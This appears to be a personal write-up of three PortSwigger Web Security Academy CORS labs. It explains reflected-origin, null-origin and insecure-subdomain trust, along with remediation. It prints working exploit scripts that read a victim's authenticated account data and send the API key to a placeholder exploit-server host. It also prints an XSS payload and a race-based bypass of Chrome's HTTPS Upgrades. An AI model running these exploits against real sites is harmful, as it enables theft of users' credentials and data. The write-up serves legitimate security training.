---
layout: default
title: "PortSwigger — CORS"
permalink: /write-ups/portswigger/cors/
---

# PortSwigger — Cross-Origin Resource Sharing (CORS)

## Overview

This page documents my notes and write-ups from the **CORS** module of PortSwigger Web Security Academy.

Cross-Origin Resource Sharing (CORS) is a browser mechanism that relaxes the Same-Origin Policy (SOP) in a controlled way, letting a server declare which foreign origins are allowed to read its responses. The single most important framing for the whole module is this: **CORS is not a protection, it is an exception to one.** The protection is the SOP, which the browser already enforces by default. CORS is the server saying "for these specific origins, relax the SOP". It follows that a CORS vulnerability is always a case of **excess permission**: the server trusts an origin it should not. "No CORS" is not a vulnerability, it just leaves the SOP intact.

Two properties of the mechanism drive every attack in this module:

- **The rule lives in the browser, the policy comes from the server:** The browser enforces CORS by reading the server's response headers, chiefly `Access-Control-Allow-Origin` (ACAO) and `Access-Control-Allow-Credentials` (ACAC). Outside a browser (curl, Burp, a Python script) CORS does not exist at all. That is precisely why these attacks require the *victim's* browser rather than the attacker's own tooling.
- **The browser blocks the read, not the send.** For a simple request, the request leaves, reaches the server, and is processed normally, the browser only hides the response from the calling JavaScript if the headers do not authorise it. This is the same shape as CSRF (the action happens, the attacker is blind), except here the goal is to *read* the authenticated response, not just to trigger an action.

What the victim's browser offers that the attacker's curl cannot is therefore twofold: **credentials** (the victim's session cookies, attached automatically) and **network position** (reachability of internal hosts such as `192.168.x.x` and intranet panels). The module progresses through servers that trust the wrong origin in increasingly subtle ways: an arbitrary reflected origin, the `null` origin, and an insecure (HTTP) sibling subdomain.

A recurring mechanical detail worth stating once: for a request that carries credentials, the browser requires the server to return a **specific** origin in `ACAO` plus `ACAC: true`. The wildcard `ACAO: *` is rejected by the browser when credentials are involved. This is exactly why so many servers reflect the received `Origin` back (to "support many origins dynamically"), and that reflection is the root of the first lab.

---

## Labs Covered and Main Technique

| # | Lab | Difficulty | Main Technique |
| --- | --- | --- | --- |
| 01 | CORS vulnerability with basic origin reflection | Apprentice | Arbitrary `Origin` reflected into `ACAO` + credentials |
| 02 | CORS vulnerability with trusted null origin | Apprentice | Opaque origin via sandboxed `iframe` to forge `Origin: null` |
| 03 | CORS vulnerability with trusted insecure protocols | Expert | Reflected XSS on an HTTP sibling subdomain chained with CORS trust, bypassing Chrome HTTPS Upgrades |

---

# Lab 01 — CORS vulnerability with basic origin reflection

## Objective

The application exposes the logged-in user's details, including an API key, through an endpoint that uses CORS. The goal is to craft JavaScript hosted on the exploit server that reads the administrator's API key from that endpoint cross-origin and exfiltrates it.

## Methodology

After logging in as `wiener:peter`, the API key was already shown on the account page, but the interesting part was in the traffic. The HTTP history showed an extra `GET /accountDetails` firing right after `GET /my-account`. The page's inline script was the source:

```html
<script>
    fetch('/accountDetails', { credentials: 'include' })
        .then(r => r.json())
        .then(j => document.getElementById('apikey').innerText = j.apikey)
</script>
```

That was the request to analyse. Its response:

```
HTTP/2 200 OK
Access-Control-Allow-Credentials: true
Content-Type: application/json; charset=utf-8

{ "username": "wiener", "email": "", "apikey": "...", "sessions": [ ... ] }
```

No `ACAO` was present when no `Origin` header was sent. Adding an arbitrary `Origin` in Repeater changed that:

```
Origin: https://anything.example
```
```
Access-Control-Allow-Origin: https://anything.example
Access-Control-Allow-Credentials: true
```

The server reflects whatever origin it receives, and pairs it with `ACAC: true`. That is the vulnerability: any website can read this authenticated response.

The exploit hosted on the exploit server:

```html
<script>
fetch('https://YOUR-LAB-ID.web-security-academy.net/accountDetails', { credentials: 'include' })
    .then(r => r.json())
    .then(data => {
        fetch('https://YOUR-EXPLOIT-SERVER.exploit-server.net/?exfil=' + encodeURIComponent(data.apikey));
    });
</script>
```

Delivering this to the victim fires the request from the admin's browser with the admin's cookie. The key lands in the exploit server's access log, and submitting it solved the lab.

## Finding

The endpoint reflects the `Origin` request header into `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true`. The combination tells the browser that the attacker's origin is allowed to read a response that was generated with the victim's credentials.

## Impact

The split of responsibility between client and server is the point to internalise here:

- **Sending the cookie is client-side.** `credentials: 'include'` on the `fetch` (plus SameSite permitting it) is what attaches the victim's cookie. The server does not decide this. Without `include`, the cross-origin request goes out with no cookie, `/accountDetails` responds unauthenticated, and nothing useful is exfiltrated.
- **Reading the response is governed by the headers.** `ACAO` (a specific reflected origin) and `ACAC: true` together authorise the calling JavaScript to read the response. Both are about the read, not the send.

A note on the pre-condition: the legitimate `/accountDetails` request was `Sec-Fetch-Site: same-origin`, while the attack is cross-site. The session cookie only travels cross-site here because the lab does not apply a restrictive `SameSite`. With `SameSite=Strict` or `Lax`, the key would not leave at all.

## Lesson Learned

The server must validate the `Origin` against a strict allow-list of trusted origins and return that exact value only on a match, never reflect the received origin unconditionally. Where credentialed cross-origin access is not needed, `ACAC: true` should not be set at all.

---

# Lab 02 — CORS vulnerability with trusted null origin

## Objective

Same endpoint and same goal as Lab 01 (exfiltrate the administrator's API key), but the server no longer reflects arbitrary origins. It trusts only the `null` origin.

## Methodology

Logged in as `wiener:peter`, the same background `GET /accountDetails` was present, returning the JSON with `ACAC: true` and no `ACAO` when no `Origin` was sent. Sending `Origin: null` in Repeater confirmed the specific trust:

```
Origin: null
```
```
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

The server reflects only `null`, not an arbitrary origin, so the Lab 01 technique does not apply. The task becomes: make the victim's browser send `Origin: null`.

The `Origin` header cannot be set manually from JavaScript (it is a forbidden header, the browser stamps it from where the code runs). Instead, `null` is produced naturally by an **opaque origin**, and a sandboxed `iframe` is the cleanest source of one:

```html
<iframe sandbox="allow-scripts" srcdoc="
<script>
fetch('https://YOUR-LAB-ID.web-security-academy.net/accountDetails', { credentials: 'include' })
    .then(r => r.json())
    .then(data => {
        fetch('https://YOUR-EXPLOIT-SERVER.exploit-server.net/?exfil=' + encodeURIComponent(data.apikey));
    });
</script>
"></iframe>
```

Delivered to the victim, the `fetch` inside the sandboxed frame goes out stamped `Origin: null`, which the server trusts, and the key is exfiltrated.

## Finding

A sandboxed `iframe` without `allow-same-origin` runs in an opaque origin, which the browser serialises to the string `null` in the `Origin` header. The `allow-scripts` token re-enables JavaScript (so the `fetch` can run) while the origin stays opaque. Adding `allow-same-origin` would hand the frame the real parent origin (the exploit server) and destroy the `null`, which is exactly why it must be left out.

A syntax detail of `srcdoc`: the attribute is delimited by double quotes, so the JavaScript inside uses single quotes, and the inner `</script>` does not prematurely close anything because it sits inside an attribute, not inside a real `<script>` element.

## Impact

Trusting `null` is worse than it looks. A developer typically adds `null` to the allow-list to accommodate "internal" cases: local files (`file:`), their own sandboxed frames, some redirects. But `null` identifies no one. It is the origin of *any* opaque context, and an attacker forges one with a single line of HTML (`<iframe sandbox>` or a `data:` URI). An allow-list entry that any anonymous context satisfies is the opposite of an allow-list.

## Lesson Learned

`null` must never appear in a CORS allow-list. Trust should be granted to concrete, named origins only.

---

# Lab 03 — CORS vulnerability with trusted insecure protocols

## Objective

The application trusts **any subdomain, regardless of protocol**, including plain HTTP. The goal is to exploit that trust to read the administrator's API key. Because the trusted origin is a subdomain rather than the attacker's site, the attacker needs code execution *on that subdomain*.

## Concept: breaking HTTPS through a trusted HTTP subdomain

The theoretical attack described by the Academy is a man-in-the-middle one: if the main site (strict HTTPS) trusts an HTTP subdomain, an on-path attacker intercepts any plain HTTP request from the victim, redirects it to `http://trusted-subdomain`, and because HTTP has no TLS to authenticate the server, forges the response. The browser attributes the trusted subdomain's origin to that forged page, which then makes the credentialed CORS request to the HTTPS main site and reads the response. HTTPS itself is never broken, the weak link is the site *trusting* an unauthenticated origin. The same insight appeared in the CSRF module's sibling-domain lab: the security of a domain is only as strong as the weakest asset it trusts.

In the lab environment a real MITM is not possible, so the MITM is replaced by the same primitive obtained another way: a **reflected XSS on the HTTP subdomain** gives code execution in the trusted origin without being on the victim's network.

## Methodology

**Recon.** The product page's "Check stock" feature opens a subdomain over HTTP:

```
http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=1&storeId=1
```

The injection point is **`productId`**, not `storeId`. A numeric `storeId` is consumed into the stock calculation and never reflected (changing it only changes the reported stock level). A `productId` that fails to resolve falls into an error message that reflects the value **raw**, in a plain HTML context:

```
HTTP/2 400 Bad Request
...
<h4>ERROR</h4>Invalid product ID: 1<INJECTION HERE>
```

The CORS trust was confirmed in Repeater: both `Origin: http://stock.YOUR-LAB-ID...` and `Origin: https://stock.YOUR-LAB-ID...` are reflected into `ACAO` with `ACAC: true`, consistent with "any subdomain regardless of protocol".

**The exfiltration payload.** Injected through `productId`, a script that reads `/accountDetails` from the main site cross-origin (with credentials) and sends the response to the exploit server log:

```html
<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true);
    req.withCredentials = true;
    req.send();
    function reqListener() {
        location = 'https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key=' + this.responseText;
    }
</script>
```

`withCredentials = true` is the `XMLHttpRequest` equivalent of `fetch`'s `credentials: 'include'`: it attaches the victim's session cookie. Because the script runs in the trusted `http://stock...` origin, the browser authorises the read, and the JSON (containing the API key) is carried in the URL to the exploit server's access log.

## The obstacle: Chrome HTTPS Upgrades

The exfiltration script above is correct, but delivering it to the victim fails on a modern Chrome, and understanding why is the core of this lab.

The vulnerable page must load as a **top-level** document over **HTTP**: the stock subdomain sends `X-Frame-Options: SAMEORIGIN` (so it cannot be hosted in an iframe), and the vulnerable checker is served over HTTP (the "insecure protocol" the lab is named for). But Chrome 115 and later ship **HTTPS Upgrades**: every top-level navigation to an `http://` URL is optimistically upgraded to `https://`, and when the upgrade cannot be satisfied, the top-level HTTP load is blocked. The victim's browser therefore never loads the HTTP page, so the XSS never runs. This was confirmed empirically by isolating the failing stage with a minimal "ping" payload (navigate back with a fixed parameter, no fetch, no cookie): the ping returned from an older browser profile but never from the victim bot, proving the bot was not even reaching the subdomain.

## The bypass: back/forward navigation to a failed-upgrade URL

Chrome's HTTPS Upgrades throttle contains a documented exception: it skips the upgrade when the navigation is **(1) a back/forward navigation and (2) to a URL that already failed to upgrade before**. The exception exists so that pressing Back does not break history state by re-running the upgrade. The exploit triggers this exception deliberately, through a race condition:

1. `window.open(xss)` opens a popup to the HTTP stock URL. Chrome blocks the load but **records that the upgrade failed** for that URL.
2. After three seconds, the opener redirects the popup to `/exploit?race`, re-running the same script, now inside the popup.
3. The script creates an iframe and moves it from `/exploit?a` to `/exploit?b`, purely to create a **history entry** to go back to.
4. When the iframe finishes loading `?b`, two navigations fire together: `location = xss` navigates the popup to the HTTP URL, and `f.contentWindow.history.back()` fires a back navigation. The popup's navigation is processed carrying the back/forward flag against a URL already marked as a failed upgrade, so the throttle's exception applies and Chrome serves the page over HTTP.

With the HTTP page finally loaded in the trusted origin, the injected script runs, reads the credentialed `/accountDetails` response, and exfiltrates the administrator's API key to the exploit server log. The full exploit hosted on the exploit server:

```html
<script>
    var xss = "http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true;req.send();function reqListener() {location='https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1";
    if (window == top && location.search == '?race') {
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {
            setTimeout(function() {
                f.onload = function() {
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                };
                f.contentWindow.location = '/exploit?b';
            }, 50);
        };
    } else if (window == top) {
        var w = window.open(xss);
        setTimeout(function() { w.location = '/exploit?race'; }, 3000);
    }
</script>
```

The three nested callbacks are not the race itself, they are the choreography that times it: `onload` waits for the `?race` page and its iframe to exist, the `setTimeout` lets the iframe settle its first load, and the iframe's `onload` fires only once `?b` has loaded, which is the single moment the history entry exists and the paired `location` / `history.back()` can trigger the exception. Only the two inner lines are the race. Note the encoding in the `xss` string: `%2b` is the `+` concatenation operator (a raw `+` would decode to a space) and `%3c/script>` is the encoded `</script>` so it does not prematurely close the exploit server's own `<script>`.

## Finding

The main application trusts any subdomain, over HTTP as well as HTTPS, in its CORS policy. Combined with a reflected XSS on the HTTP stock subdomain (the `productId` error message), an attacker who gets the victim to the subdomain executes JavaScript in a trusted origin and reads the main site's credentialed `/accountDetails` response. On a current Chrome, reaching the HTTP subdomain as a top-level document additionally requires bypassing HTTPS Upgrades through a back/forward navigation to a URL whose upgrade previously failed.

## Impact

Two distinct vulnerabilities are chained: an over-permissive CORS allow-list (trusting insecure subdomains) and a reflected XSS on that subdomain. Neither is sufficient alone, together they expose the administrator's API key. This is the recurring red-team lesson that a low-severity issue on a peripheral asset (an XSS on a stock-checker subdomain) becomes critical when it sits inside a trust boundary that a more important system relies on. The HTTPS Upgrades hurdle also shows that a browser hardening feature raised the bar for exploitation (the attack fails on a naive delivery) without closing the underlying server-side flaw: the CORS misconfiguration and the XSS are still there, the exploit just needs a more elaborate delivery.

## Lesson Learned

A CORS allow-list must never trust origins by pattern (all subdomains) or over insecure protocols. Each trusted origin should be a concrete HTTPS origin. Separately, the subdomain's reflected XSS must be fixed by output-encoding the reflected parameter. On the offensive side, the lasting lessons are methodological: a minimal isolating test (the "ping") pinpointed the failing stage (the top-level HTTP load being blocked) far faster than iterating on the full payload, and the bypass itself came from reading how the browser's own upgrade logic treats back/forward navigations, not from a cleverer injection. The attack logic was correct all along, what the lab tested at Expert level was defeating a client-side defense that sits between a working payload and its execution.


---

# General Takeaways

## Common Patterns Across Labs

Three ideas run through the module.

The first is **read, not send**. The browser never stops the request from leaving with the victim's cookie, it stops the attacker's script from reading the response. Every lab is an attempt to get the server to authorise that read for an origin the attacker controls. Keeping "sending the cookie" (client-side: `credentials: 'include'` plus SameSite) separate from "reading the response" (server headers: a specific `ACAO` plus `ACAC: true`) was the single most useful mental model, and it explains why `ACAO: *` is rejected with credentials.

The second is **trusting the wrong origin**. The vulnerability is always excess permission, expressed differently each time: reflecting any origin (Lab 01), trusting the unforgeable-looking but trivially forged `null` (Lab 02), or trusting insecure sibling subdomains (Lab 03). The defensive counterpart is a single rule: trust concrete, named HTTPS origins only.

The third is **chaining**. When the trusted origin is not the attacker's own site, CORS alone is not enough. The attacker needs code execution inside that origin. In Lab 03 that came from a reflected XSS on the trusted subdomain, standing in for the MITM the theory describes. A CORS trust is a trust boundary, and it inherits the weakness of every asset inside it.

## Testing Methodology

My general workflow for CORS testing:

1. Find endpoints that return sensitive data and are read cross-origin (look for a background `fetch` with `credentials: 'include'` and a JSON response).
2. In Repeater, add an `Origin` header and observe `ACAO` / `ACAC`. Test an arbitrary origin, then `null`, then a subdomain over both `http://` and `https://`, to map exactly what the server trusts.
3. If an arbitrary origin is reflected with `ACAC: true`, host a direct `fetch` exfiltration script on the exploit server.
4. If only `null` is trusted, generate it with a sandboxed `iframe` (`sandbox="allow-scripts"`, no `allow-same-origin`).
5. If only subdomains are trusted, look for code execution on a trusted subdomain (reflected or stored XSS). Chain it with the CORS read.
6. Exfiltrate to the exploit server through the path or query string (the access log records it). A single host has no wildcard DNS, so data goes in the URL, not a subdomain.
7. Validate with "View exploit" first, then "Deliver to victim", and if they diverge, isolate the failing stage with a minimal payload rather than editing the full one.

## Remediation Notes

- Validate the `Origin` against a strict allow-list of concrete, trusted origins, and return that exact value in `ACAO` only on a match. Never reflect the received origin.
- Never include `null` in the allow-list.
- Never trust origins by pattern (all subdomains) or over insecure protocols, list concrete HTTPS origins.
- Only set `Access-Control-Allow-Credentials: true` when credentialed cross-origin access is genuinely required. Remember that `ACAO: *` is incompatible with it.
- Treat every trusted origin as part of the main application's attack surface: an XSS or a forgeable context on a trusted subdomain is an exposure of the main site.

---

# Final Reflection

CORS inverts the usual intuition about headers: the dangerous configuration is not a missing header but a too-generous one. Because the enforcement lives entirely in the browser, the whole module is about convincing the server to tell the victim's browser that the attacker's origin is allowed to read an authenticated response, and the three flavours (reflected origin, `null`, and insecure subdomain) are just different ways a server can be led into that.

The most transferable insight is the separation between sending credentials and reading the response, which dissolves most of the confusion about why an attack does or does not work. The most memorable practical lesson came from the hardest lab: the CORS-plus-insecure-subdomain chain now runs into modern browsers hardening against insecure navigations (Chrome's HTTPS Upgrades), and solving it required not a cleverer injection but the discipline to isolate the failing stage, read the cause, and then exploit a documented exception in the browser's own upgrade logic. The attack logic was right all along, the Expert-level challenge was defeating the client-side defense standing between a working payload and its execution.
